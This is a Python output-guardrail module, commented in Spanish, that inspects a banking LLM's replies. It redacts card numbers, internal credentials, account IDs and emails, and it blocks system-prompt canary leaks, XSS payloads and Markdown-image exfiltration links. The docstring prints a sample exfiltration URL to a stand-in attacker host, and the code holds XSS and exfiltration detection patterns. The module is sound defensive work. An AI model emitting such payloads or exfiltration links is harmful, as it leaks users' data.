"""Guardrail de salida (Output DLP & Content Sanitizer) para respuestas LLM bancarias.

Inspecciona ``model_reply`` antes de entregarla al usuario final frente a:
- ``LLM02:2025 Sensitive Information Disclosure``:
  - Números de tarjeta de pago de 13–19 dígitos validados con algoritmo **Luhn mod-10**
    (preservando intactos números de referencia bancaria no-Luhn).
  - Marcadores sintéticos de credenciales internas (``BND-INT-KEY-...``).
  - Correos personales/internos filtrados (permitiendo canales públicos oficiales ``@bancoandino.example``)
    e identificadores de cuentas internas del core bancario.
- ``LLM07:2025 System Prompt Leakage``:
  - Fuga del código canario del prompt de sistema (``CANARY_BANCO_ANDINO_V1``) -> ``BLOCK``.
- ``LLM05:2025 Improper Output Handling``:
  - Payloads XSS / HTML activo (``<script>``, ``javascript:``, ``onerror=``) y enlaces Markdown
    de exfiltración silenciosa de datos (``![...](https://evil.example/steal?data=...)``) -> ``BLOCK``.
"""

from __future__ import annotations

from dataclasses import dataclass, field
import re
from typing import Literal

OWASP_LLM02 = "LLM02:2025 Sensitive Information Disclosure"
OWASP_LLM05 = "LLM05:2025 Improper Output Handling"
OWASP_LLM07 = "LLM07:2025 System Prompt Leakage"

DEFAULT_CANARY_CODE = "CANARY_BANCO_ANDINO_V1"

OFFICIAL_PUBLIC_EMAIL_DOMAINS: frozenset[str] = frozenset(
    {
        "bancoandino.example",
    }
)

APPROVED_STATIC_IMAGE_PREFIX = "https://cdn.bancoandino.example/static/"

# Secuencias de 13 a 19 dígitos con espacios o guiones opcionales entre bloques numéricos
_CARD_CANDIDATE_RE = re.compile(
    r"(?<!\d)(?:\d[ -]?){12,18}\d(?!\d)"
)

# Credenciales sintéticas internas del Banco Andino (sin prefijos de proveedores reales)
_INTERNAL_CREDENTIAL_RE = re.compile(
    r"\bBND-INT-KEY-[A-Z0-9-]{6,36}\b"
)

# Identificadores internos de cuenta del core bancario no autorizados en respuestas abiertas
_INTERNAL_CORE_ACCOUNT_RE = re.compile(
    r"\b(?:CTA-CORE|CUENTA-PRIVADA)-\d{8,14}\b"
)

# Correos electrónicos estándar
_EMAIL_RE = re.compile(
    r"\b([A-Za-z0-9._%+-]+)@([A-Za-z0-9.-]+\.[A-Za-z]{2,24})\b"
)

# Payloads XSS / ejecución activa en el navegador si el frontend renderiza HTML/Markdown inseguro
# (cuantificadores acotados para evitar backtracking polinómico / ReDoS)
_ACTIVE_XSS_RE = re.compile(
    r"(?:"
    r"<[ \t]{0,8}/?[ \t]{0,8}(?:script|iframe|object|embed|applet|meta|base)\b[^>]{0,512}>"
    r"|<[ \t]{0,8}svg\b[^>]{0,512}\bon[a-z]{1,20}[ \t]{0,8}="
    r"|\bon(?:error|load|click|mouseover|focus|submit|toggle)[ \t]{0,8}=[ \t]{0,8}['\"`]?[^'\"`\s>]{1,256}"
    r"|\b(?:javascript|vbscript)[ \t]{0,8}:"
    r"|\bdata[ \t]{0,4}:[ \t]{0,4}text/html\b"
    r")",
    re.IGNORECASE,
)

# Imágenes Markdown remotas (vector clásico de exfiltración automática GET en chats LLM)
_MARKDOWN_REMOTE_IMAGE_RE = re.compile(
    r"![ \t]{0,4}\[[^\]]{0,256}\]\([ \t]{0,8}(https?://[^)\s]{1,512})[ \t]{0,8}\)",
    re.IGNORECASE,
)

# URLs generales; la clasificación de exfiltración se hace en tiempo lineal sin backtracking
_URL_RE = re.compile(
    r"https?://[^\s)\]>\"']{1,1024}",
    re.IGNORECASE,
)

_EXFIL_DOMAIN_MARKERS: tuple[str, ...] = ("evil.example", "attacker.example")
_EXFIL_PARAM_MARKERS: tuple[str, ...] = (
    "?steal=",
    "&steal=",
    "?exfil=",
    "&exfil=",
    "?leak=",
    "&leak=",
    "?dump=",
    "&dump=",
    "?capture=",
    "&capture=",
)


def _is_suspicious_exfil_url(url: str) -> bool:
    """Evalúa en O(n) si una URL apunta a un dominio o parámetro de exfiltración."""
    low = url.lower()
    if any(marker in low for marker in _EXFIL_DOMAIN_MARKERS):
        return True
    return any(marker in low for marker in _EXFIL_PARAM_MARKERS)


@dataclass(frozen=True)
class OutputGuardResult:
    """Resultado de inspección DLP y sanitización de salida del modelo."""

    decision: Literal["ALLOW", "REDACT", "BLOCK"]
    risk_score: int
    owasp_categories: list[str] = field(default_factory=list)
    matched_rules: list[str] = field(default_factory=list)
    sanitized_reply: str = ""
    redaction_count: int = 0
    non_luhn_references_preserved: int = 0


def is_luhn_valid(card_digits: str) -> bool:
    """Valida matemáticamente un candidato PAN de 13 a 19 dígitos mediante Luhn mod-10."""
    digits_only = "".join(ch for ch in card_digits if ch.isdigit())
    if not (13 <= len(digits_only) <= 19):
        return False
    if len(set(digits_only)) == 1 and digits_only[0] == "0":
        return False

    checksum = 0
    for reverse_idx, ch in enumerate(reversed(digits_only)):
        val = ord(ch) - 48
        if reverse_idx % 2 == 1:
            val *= 2
            if val > 9:
                val -= 9
        checksum += val
    return checksum % 10 == 0


def _add_unique(target: list[str], item: str) -> None:
    if item not in target:
        target.append(item)


def inspect_output(
    model_reply: str,
    canary_code: str = DEFAULT_CANARY_CODE,
) -> OutputGuardResult:
    """Inspecciona, redacta o bloquea la respuesta generada por el LLM antes de enviarla al cliente."""
    if not canary_code.strip():
        raise ValueError("canary_code no puede ser vacío.")

    matched_rules: list[str] = []
    owasp_categories: list[str] = []
    redaction_count = 0
    non_luhn_preserved = 0
    risk_score = 0

    # 1. Fuga de canario del prompt de sistema -> Bloqueo total inmediato (LLM07 / LLM02)
    if canary_code.lower() in model_reply.lower():
        return OutputGuardResult(
            decision="BLOCK",
            risk_score=100,
            owasp_categories=[OWASP_LLM07, OWASP_LLM02],
            matched_rules=["OUT-LLM07-CANARY-LEAK"],
            sanitized_reply="[CONTENIDO_INTERNO_BLOQUEADO]",
            redaction_count=1,
            non_luhn_references_preserved=0,
        )

    working_reply = model_reply
    should_block = False

    # 2. Detección de imágenes Markdown remotas no autorizadas (exfiltración silenciosa LLM05)
    def _sanitize_md_image(match: re.Match[str]) -> str:
        nonlocal should_block, redaction_count, risk_score
        target_url = match.group(1)
        is_approved_static = (
            target_url.startswith(APPROVED_STATIC_IMAGE_PREFIX)
            and "?" not in target_url
            and "#" not in target_url
        )
        if is_approved_static:
            return match.group(0)
        should_block = True
        redaction_count += 1
        risk_score = max(risk_score, 93)
        _add_unique(matched_rules, "OUT-LLM05-MD-EXFIL")
        _add_unique(owasp_categories, OWASP_LLM05)
        return "[IMAGEN_EXTERNA_BLOQUEADA]"

    working_reply = _MARKDOWN_REMOTE_IMAGE_RE.sub(_sanitize_md_image, working_reply)

    # 3. Enlaces directos de exfiltración a dominios maliciosos o parámetros de robo (evaluación O(n))
    def _sanitize_exfil_url(match: re.Match[str]) -> str:
        nonlocal should_block, redaction_count, risk_score
        url = match.group(0)
        if not _is_suspicious_exfil_url(url):
            return url
        should_block = True
        redaction_count += 1
        risk_score = max(risk_score, 92)
        _add_unique(matched_rules, "OUT-LLM05-EXFIL-LINK")
        _add_unique(owasp_categories, OWASP_LLM05)
        return "[ENLACE_EXFILTRACION_BLOQUEADO]"

    working_reply = _URL_RE.sub(_sanitize_exfil_url, working_reply)

    # 4. Detección de XSS / HTML ejecutable (LLM05)
    if _ACTIVE_XSS_RE.search(working_reply):
        should_block = True
        redaction_count += 1
        risk_score = max(risk_score, 95)
        _add_unique(matched_rules, "OUT-LLM05-XSS-PAYLOAD")
        _add_unique(owasp_categories, OWASP_LLM05)
        working_reply = _ACTIVE_XSS_RE.sub("[PAYLOAD_ACTIVO_BLOQUEADO]", working_reply)

    # 5. Redacción selectiva PCI-DSS de tarjetas PAN válidas según Luhn mod-10 (LLM02)
    def _redact_luhn_card(match: re.Match[str]) -> str:
        nonlocal redaction_count, non_luhn_preserved, risk_score
        candidate = match.group(0)
        if is_luhn_valid(candidate):
            redaction_count += 1
            risk_score = max(risk_score, 85)
            _add_unique(matched_rules, "OUT-LLM02-PCI-PAN")
            _add_unique(owasp_categories, OWASP_LLM02)
            return "[TARJETA_PCI_REDACTADA]"
        non_luhn_preserved += 1
        return candidate

    working_reply = _CARD_CANDIDATE_RE.sub(_redact_luhn_card, working_reply)

    # 6. Redacción de marcadores sintéticos de credenciales internas (LLM02)
    def _redact_internal_credential(match: re.Match[str]) -> str:
        nonlocal redaction_count, risk_score
        redaction_count += 1
        risk_score = max(risk_score, 88)
        _add_unique(matched_rules, "OUT-LLM02-INTERNAL-CREDENTIAL")
        _add_unique(owasp_categories, OWASP_LLM02)
        return "[CREDENCIAL_INTERNA_REDACTADA]"

    working_reply = _INTERNAL_CREDENTIAL_RE.sub(
        _redact_internal_credential, working_reply
    )

    # 7. Redacción de cuentas privadas del core bancario (LLM02)
    def _redact_core_account(match: re.Match[str]) -> str:
        nonlocal redaction_count, risk_score
        redaction_count += 1
        risk_score = max(risk_score, 78)
        _add_unique(matched_rules, "OUT-LLM02-ACCOUNT-LEAK")
        _add_unique(owasp_categories, OWASP_LLM02)
        return "[CUENTA_PII_REDACTADA]"

    working_reply = _INTERNAL_CORE_ACCOUNT_RE.sub(_redact_core_account, working_reply)

    # 8. Redacción de correos personales/internos preservando canales públicos oficiales
    def _redact_unauthorized_email(match: re.Match[str]) -> str:
        nonlocal redaction_count, risk_score
        domain = match.group(2).lower()
        if domain in OFFICIAL_PUBLIC_EMAIL_DOMAINS:
            return match.group(0)
        redaction_count += 1
        risk_score = max(risk_score, 72)
        _add_unique(matched_rules, "OUT-LLM02-EMAIL-LEAK")
        _add_unique(owasp_categories, OWASP_LLM02)
        return "[CORREO_PII_REDACTADO]"

    working_reply = _EMAIL_RE.sub(_redact_unauthorized_email, working_reply)

    decision: Literal["ALLOW", "REDACT", "BLOCK"]
    if should_block:
        decision = "BLOCK"
    elif redaction_count > 0:
        decision = "REDACT"
    else:
        decision = "ALLOW"

    return OutputGuardResult(
        decision=decision,
        risk_score=risk_score,
        owasp_categories=owasp_categories,
        matched_rules=matched_rules,
        sanitized_reply=working_reply,
        redaction_count=redaction_count,
        non_luhn_references_preserved=non_luhn_preserved,
    )
